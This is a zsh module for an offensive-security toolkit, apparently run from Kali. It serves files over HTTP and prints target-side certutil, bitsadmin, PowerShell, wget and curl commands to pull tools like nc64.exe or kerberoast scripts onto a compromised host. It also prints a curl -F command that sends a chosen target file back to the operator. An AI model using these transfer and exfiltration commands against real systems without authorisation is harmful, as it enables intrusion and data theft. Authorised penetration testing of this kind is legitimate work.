# ii-module: fast-server
# description: Fast HTTP file delivery; upload serves a Kali file to the target

typeset -gA II_FS_KEYWORDS=(
  nc64 'nc64*.exe'
  nc32 'nc32*.exe'
  kerberoas 'kerberoast*'
)

ii_fs_state_dir() {
  REPLY="${II_FS_STATE_DIR:-${HOME}/.config/ii/module/fast-server}"
}

ii_fs_resolve_var() {
  # Non-empty lowercase shell parameter first, then the live tmux ii_ value.
  local name="$1" val=''
  val="${(P)name:-}"
  if [[ -z "$val" && -n "${TMUX:-}" && $+commands[tmux] -eq 1 ]]; then
    val="$(tmux show-environment "ii_${name}" 2>/dev/null)" || val=''
    val="${val#ii_${name}=}"
  fi
  REPLY="$val"
}

ii_fs_read_line() {
  # Prompt for one line. Non-tty shells consume II_FS_PROMPTS (newline-separated)
  # so contracts can drive prompts deterministically without a terminal.
  local prompt="$1" answer=''
  REPLY=''
  if [[ -n "${II_FS_PROMPTS:-}" ]]; then
    REPLY="${II_FS_PROMPTS%%$'\n'*}"
    if [[ "$II_FS_PROMPTS" == *$'\n'* ]]; then II_FS_PROMPTS="${II_FS_PROMPTS#*$'\n'}"; else II_FS_PROMPTS=''; fi
    return 0
  fi
  if [[ -t 0 ]]; then
    print -n -- "$prompt"
    read -r answer || return 1
  elif [[ -r /dev/tty && -w /dev/tty ]]; then
    print -n -- "$prompt" >/dev/tty
    read -r answer </dev/tty || return 1
  else
    return 1
  fi
  REPLY="$answer"
}

ii_fs_url_encode() {
  local text="$1" out='' char i
  for (( i = 0; i < ${#text}; i++ )); do
    char="${text:$i:1}"
    case "$char" in
      [a-zA-Z0-9._~-]) out+="$char" ;;
      ' ') out+='%20' ;;
      '#') out+='%23' ;;
      '?') out+='%3F' ;;
      '&') out+='%26' ;;
      *) out+="$char" ;;
    esac
  done
  REPLY="$out"
}

ii_fs_port_status() {
  # Exit codes: 0 free, 2 in use (EADDRINUSE), 3 permission denied (EACCES), 4 other.
  python3 -c '
import socket, sys
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    sock.bind(("0.0.0.0", int(sys.argv[1])))
except OSError as exc:
    if exc.errno == 98:
        sys.exit(2)
    if exc.errno == 13:
        sys.exit(3)
    sys.exit(4)
finally:
    sock.close()
' "$1"
}

ii_fs_pick_port() {
  # status is a read-only zsh special parameter; use port_status instead.
  local wanted="${1:-}" port port_status=0 reasons=''
  if [[ -n "$wanted" ]]; then
    ii_fs_port_status "$wanted" || port_status=$?
    case "$port_status" in
      0) REPLY="$wanted"; return 0 ;;
      2) print -u2 -- "ii: fast-server: port $wanted is already in use"; return 1 ;;
      3) print -u2 -- "ii: fast-server: cannot bind port $wanted (permission denied)"; return 1 ;;
      *) print -u2 -- "ii: fast-server: cannot bind port $wanted"; return 1 ;;
    esac
  fi
  for port in 80 81 82 83 84; do
    port_status=0
    ii_fs_port_status "$port" || port_status=$?
    case "$port_status" in
      0) REPLY="$port"; return 0 ;;
      2) reasons+="${reasons:+, }$port in use" ;;
      3) reasons+="${reasons:+, }$port permission denied" ;;
      *) reasons+="${reasons:+, }$port unavailable" ;;
    esac
  done
  print -u2 -- "ii: fast-server: no free port in 80-84 (${reasons})"
  return 1
}

ii_fs_bins_load() {
  local state_dir bins_file line
  typeset -g II_FS_BINS_LINES=()
  ii_fs_state_dir
  state_dir="$REPLY"
  bins_file="${state_dir}/bins.tsv"
  if [[ -f "$bins_file" ]]; then
    while IFS= read -r line; do
      [[ -n "$line" ]] && II_FS_BINS_LINES+=("$line")
    done <"$bins_file"
  fi
}

ii_fs_bins_save() {
  local state_dir bins_file temp
  ii_fs_state_dir
  state_dir="$REPLY"
  mkdir -p -- "$state_dir" || return 1
  bins_file="${state_dir}/bins.tsv"
  temp="$(mktemp "${state_dir}/.bins.XXXXXXXX")" || return 1
  if (( ${#II_FS_BINS_LINES} )); then
    print -rl -- "${II_FS_BINS_LINES[@]}" >"$temp" || { command rm -f -- "$temp"; return 1; }
  else
    : >"$temp" || { command rm -f -- "$temp"; return 1; }
  fi
  command mv -f -- "$temp" "$bins_file" || { command rm -f -- "$temp"; return 1; }
}

ii_fs_build_entries() {
  # Picker entries are LABEL<TAB>KIND<TAB>DATA with KIND bin or kw.
  local bins_line label bin_path kw
  typeset -g II_FS_PICKER_ENTRIES=()
  for bins_line in "${II_FS_BINS_LINES[@]}"; do
    label="${bins_line%%$'\t'*}"
    bin_path="${bins_line#*$'\t'}"
    [[ -n "$label" && -n "$bin_path" ]] && II_FS_PICKER_ENTRIES+=("$label"$'\t'"bin"$'\t'"$bin_path")
  done
  for kw in ${(k)II_FS_KEYWORDS}; do
    II_FS_PICKER_ENTRIES+=("$kw"$'\t'"kw"$'\t'"${II_FS_KEYWORDS[$kw]}")
  done
}

ii_fs_pick_lfile() {
  local result action line label rest kind data new_label new_path other located selected
  local -a entries=() result_lines=() updated=() remaining=()
  (( $+commands[fzf] )) || { print -u2 -- 'ii: fast-server: required command not found: fzf'; return 1; }
  ii_fs_bins_load
  ii_fs_build_entries
  entries=("${II_FS_PICKER_ENTRIES[@]}")
  while true; do
    result="$(printf '%s\n' "${entries[@]}" | \
      fzf --sync --layout=reverse --prompt='ii fast-server file> ' \
        --height='60%' --border \
        --border-label=' Enter select | a add bin | e edit path | d delete | q quit ' \
        $'--delimiter=\t' --with-nth=1 \
        --expect=enter,a,e,d \
        '--preview=cut -f2-' \
        --footer='Enter select  a add bin  e edit path  d delete  q quit' --no-separator)" || return 1
    [[ -n "$result" ]] || return 1
    result_lines=("${(@f)result}")
    if [[ "${result_lines[1]:-}" == (enter|a|e|d) ]]; then
      action="${result_lines[1]}"
      line="${result_lines[2]:-}"
    else
      action=enter
      line="${result_lines[1]}"
    fi
    # Add needs no selection; every other action does.
    [[ -z "$line" && "$action" != a ]] && return 1
    label="${line%%$'\t'*}"
    rest="${line#*$'\t'}"
    kind="${rest%%$'\t'*}"
    data="${rest#*$'\t'}"
    case "$action" in
      enter)
        if [[ "$kind" == bin ]]; then
          REPLY="$data"
          return 0
        fi
        located="$(locate -- "$data" 2>/dev/null | head -n 500)" || true
        if [[ -z "$located" ]]; then
          print -u2 -- "ii: fast-server: locate found no matches for: $data"
          continue
        fi
        selected="$(printf '%s\n' "$located" | \
          fzf --sync --prompt='ii locate> ' --height='60%' --border)" || return 1
        [[ -n "$selected" ]] || return 1
        REPLY="$selected"
        return 0
        ;;
      a)
        if ii_fs_read_line 'new bin label> '; then
          new_label="$REPLY"
          if [[ -n "$new_label" ]] && ii_fs_read_line "path for $new_label> "; then
            new_path="$REPLY"
            if [[ -n "$new_path" ]]; then
              II_FS_BINS_LINES+=("$new_label"$'\t'"$new_path")
              ii_fs_bins_save || return 1
              ii_fs_build_entries
              entries=("${II_FS_PICKER_ENTRIES[@]}")
              continue
            fi
          fi
        fi
        print -u2 -- 'ii: fast-server: add cancelled'
        continue
        ;;
      e)
        if [[ "$kind" != bin ]]; then
          print -u2 -- 'ii: fast-server: keywords are defined in the module, not editable here'
          continue
        fi
        if ii_fs_read_line "new path for $label [$data]> "; then
          new_path="$REPLY"
          if [[ -n "$new_path" ]]; then
            updated=()
            for other in "${II_FS_BINS_LINES[@]}"; do
              if [[ "${other%%$'\t'*}" == "$label" ]]; then
                updated+=("$label"$'\t'"$new_path")
              else
                updated+=("$other")
              fi
            done
            II_FS_BINS_LINES=("${updated[@]}")
            ii_fs_bins_save || return 1
            ii_fs_build_entries
            entries=("${II_FS_PICKER_ENTRIES[@]}")
            continue
          fi
        fi
        print -u2 -- 'ii: fast-server: edit cancelled'
        continue
        ;;
      d)
        if [[ "$kind" != bin ]]; then
          print -u2 -- 'ii: fast-server: keywords are defined in the module, not removable here'
          continue
        fi
        remaining=()
        for other in "${II_FS_BINS_LINES[@]}"; do
          [[ "${other%%$'\t'*}" == "$label" ]] || remaining+=("$other")
        done
        II_FS_BINS_LINES=("${remaining[@]}")
        ii_fs_bins_save || return 1
        ii_fs_build_entries
        entries=("${II_FS_PICKER_ENTRIES[@]}")
        continue
        ;;
    esac
  done
}

ii_fs_upload() {
  # Storage locals use _val suffixes: a local named lhost/lfile/rdir would
  # shadow the global variables that ii_fs_resolve_var looks up dynamically.
  local shell_type='' lfile_val='' rdir_val='' lport_val=''
  while (( $# )); do
    case "$1" in
      --shell)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --shell needs a value'; return 2; }
        shell_type="$2"; shift ;;
      --lfile)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --lfile needs a value'; return 2; }
        lfile_val="$2"; shift ;;
      --rdir)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --rdir needs a value'; return 2; }
        rdir_val="$2"; shift ;;
      --lport)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --lport needs a value'; return 2; }
        lport_val="$2"; shift ;;
      *) print -u2 -- "ii: fast-server: unknown upload option: $1"; return 2 ;;
    esac
    shift
  done
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-server: usage: ii m fast-server upload --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N]'
      return 2 ;;
    *) print -u2 -- "ii: fast-server: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val=''
  ii_fs_resolve_var lhost
  lhost_val="$REPLY"
  [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-server: lhost is not set; use ii s lhost <ip>'; return 1; }

  if [[ -z "$lfile_val" ]]; then
    ii_fs_resolve_var lfile
    lfile_val="$REPLY"
  fi
  if [[ -z "$lfile_val" ]]; then
    if ii_fs_pick_lfile; then
      lfile_val="$REPLY"
    else
      print -u2 -- 'ii: fast-server: no file selected'
      return 1
    fi
  fi
  [[ -f "$lfile_val" ]] || { print -u2 -- "ii: fast-server: lfile is not a regular file: $lfile_val"; return 1; }
  local file_name l_file_dir
  file_name="${lfile_val##*/}"
  l_file_dir="${lfile_val%/*}"
  [[ "$l_file_dir" == "$lfile_val" ]] && l_file_dir='.'

  local rdir_from_default=0
  if [[ -z "$rdir_val" ]]; then
    ii_fs_resolve_var rdir
    rdir_val="$REPLY"
  fi
  if [[ -z "$rdir_val" ]]; then
    case "$shell_type" in
      cmd) rdir_val='%TEMP%' ;;
      powershell) rdir_val='$env:temp' ;;
      bash) rdir_val='/tmp' ;;
    esac
    rdir_from_default=1
  fi
  if (( rdir_from_default )) && [[ -t 0 || -n "${II_FS_PROMPTS:-}" ]]; then
    print -r -- "target rdir: $rdir_val"
    if ii_fs_read_line 'confirm [Enter] or type new value> '; then
      [[ -n "$REPLY" ]] && rdir_val="$REPLY"
    fi
  fi

  local rfile rd
  case "$shell_type" in
    cmd|powershell) rfile="${rdir_val%\\}\\${file_name}" ;;
    bash)
      rd="${rdir_val%/}"
      [[ -n "$rd" ]] || rd='/'
      rfile="$rd/${file_name}"
      ;;
  esac

  if [[ -z "$lport_val" ]]; then
    ii_fs_resolve_var lport
    lport_val="$REPLY"
  fi

  local port
  ii_fs_pick_port "$lport_val" || return 1
  port="$REPLY"

  local url_name d_url header
  ii_fs_url_encode "$file_name"
  url_name="$REPLY"
  d_url="http://${lhost_val}:${port}/${url_name}"
  case "$shell_type" in
    cmd) header='[ Windows ]' ;;
    powershell) header='[ PowerShell ]' ;;
    bash) header='[ Bash ]' ;;
  esac

  if ii_zsh_color_enabled; then
    print -r -- $'\e[35m'"$header"$'\e[0m'
  else
    print -r -- "$header"
  fi
  case "$shell_type" in
    cmd)
      print -r -- "certutil.exe -urlcache -split -f \"${d_url}\" \"${rfile}\""
      print -r -- "bitsadmin.exe /transfer ii-download /download /priority normal \"${d_url}\" \"${rfile}\""
      print -r -- "powershell.exe -NoProfile -Command \"Invoke-WebRequest -UseBasicParsing -Uri '${d_url}' -OutFile '${rfile}'\""
      print -r -- "wget.exe \"${d_url}\" -O \"${rfile}\""
      print -r -- "curl.exe -L \"${d_url}\" -o \"${rfile}\""
      ;;
    powershell)
      print -r -- "Invoke-WebRequest -UseBasicParsing -Uri '${d_url}' -OutFile \"${rfile}\""
      print -r -- "curl.exe -L \"${d_url}\" -o \"${rfile}\""
      ;;
    bash)
      print -r -- "wget \"${d_url}\" -O \"${rfile}\""
      print -r -- "curl -L \"${d_url}\" -o \"${rfile}\""
      ;;
  esac

  (( $+commands[python3] )) || { print -u2 -- 'ii: fast-server: required command not found: python3'; return 1; }
  print -r -- ''
  print -r -- "serving ${l_file_dir} on 0.0.0.0:${port} (Ctrl-C to stop)"
  python3 -m http.server "$port" --bind 0.0.0.0 --directory "$l_file_dir"
}

ii_fs_download() {
  # Target pushes a file to Kali: print the target-side curl upload command, then
  # run uploadserver in the current directory (the landing dir). Storage locals use
  # _val suffixes so they do not shadow the globals ii_fs_resolve_var looks up.
  local shell_type='' rfile_val='' lport_val=''
  while (( $# )); do
    case "$1" in
      --shell)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --shell needs a value'; return 2; }
        shell_type="$2"; shift ;;
      --rfile)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --rfile needs a value'; return 2; }
        rfile_val="$2"; shift ;;
      --lport)
        [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-server: --lport needs a value'; return 2; }
        lport_val="$2"; shift ;;
      *) print -u2 -- "ii: fast-server: unknown download option: $1"; return 2 ;;
    esac
    shift
  done
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-server: usage: ii m fast-server download --shell (cmd|powershell|bash) [--rfile PATH] [--lport N]'
      return 2 ;;
    *) print -u2 -- "ii: fast-server: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val=''
  ii_fs_resolve_var lhost
  lhost_val="$REPLY"
  [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-server: lhost is not set; use ii s lhost <ip>'; return 1; }

  if [[ -z "$rfile_val" ]]; then
    ii_fs_resolve_var rfile
    rfile_val="$REPLY"
  fi
  [[ -n "$rfile_val" ]] || { print -u2 -- 'ii: fast-server: rfile is required (target file path); use --rfile PATH'; return 1; }

  # A bare filename is joined with the shell-default target dir, confirmed when interactive.
  local rdir_default=''
  case "$shell_type" in
    cmd) rdir_default='%TEMP%' ;;
    powershell) rdir_default='$env:temp' ;;
    bash) rdir_default='/tmp' ;;
  esac
  if [[ "$rfile_val" != */ && "$rfile_val" != *\\* ]]; then
    case "$shell_type" in
      cmd|powershell) rfile_val="${rdir_default}\\${rfile_val}" ;;
      bash) rfile_val="${rdir_default}/${rfile_val}" ;;
    esac
    if [[ -t 0 || -n "${II_FS_PROMPTS:-}" ]]; then
      print -r -- "target rfile: $rfile_val"
      if ii_fs_read_line 'confirm [Enter] or type new value> '; then
        [[ -n "$REPLY" ]] && rfile_val="$REPLY"
      fi
    fi
  fi

  local base="${rfile_val##*/}"
  base="${base##*\\}"

  if [[ -z "$lport_val" ]]; then
    ii_fs_resolve_var lport
    lport_val="$REPLY"
  fi
  local port
  ii_fs_pick_port "$lport_val" || return 1
  port="$REPLY"

  local d_url header
  d_url="http://${lhost_val}:${port}/upload"
  case "$shell_type" in
    cmd) header='[ Windows ]' ;;
    powershell) header='[ PowerShell ]' ;;
    bash) header='[ Bash ]' ;;
  esac

  if ii_zsh_color_enabled; then
    print -r -- $'\e[35m'"$header"$'\e[0m'
  else
    print -r -- "$header"
  fi
  case "$shell_type" in
    cmd|powershell)
      print -r -- "curl.exe -F \"files=@${rfile_val}\" \"${d_url}\""
      ;;
    bash)
      print -r -- "curl -F \"files=@${rfile_val}\" \"${d_url}\""
      ;;
  esac

  local us_bin landing
  if (( $+commands[uploadserver] )); then
    us_bin="${commands[uploadserver]}"
  elif [[ -x "${HOME}/.local/bin/uploadserver" ]]; then
    us_bin="${HOME}/.local/bin/uploadserver"
  else
    print -u2 -- 'ii: fast-server: required command not found: uploadserver'
    return 1
  fi

  landing="$(pwd)"
  print -r -- ''
  print -r -- "receiving ${base} into ${landing} on 0.0.0.0:${port}; collisions auto-rename to \"<name> (N).ext\"; Ctrl-C to stop"
  "$us_bin" "$port" --bind 0.0.0.0 --directory "$landing"
}

ii_module_fast_server_run() {
  local subcommand="${1:-}"
  if [[ -z "$subcommand" ]]; then
    print -r -- 'usage: ii m fast-server upload --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N]'
    print -r -- '       ii m fast-server download --shell (cmd|powershell|bash) [--rfile PATH] [--lport N]'
    return 0
  fi
  shift
  case "$subcommand" in
    upload) ii_fs_upload "$@" ;;
    download) ii_fs_download "$@" ;;
    *) print -u2 -- "ii: fast-server: unknown subcommand: $subcommand"; return 2 ;;
  esac
}
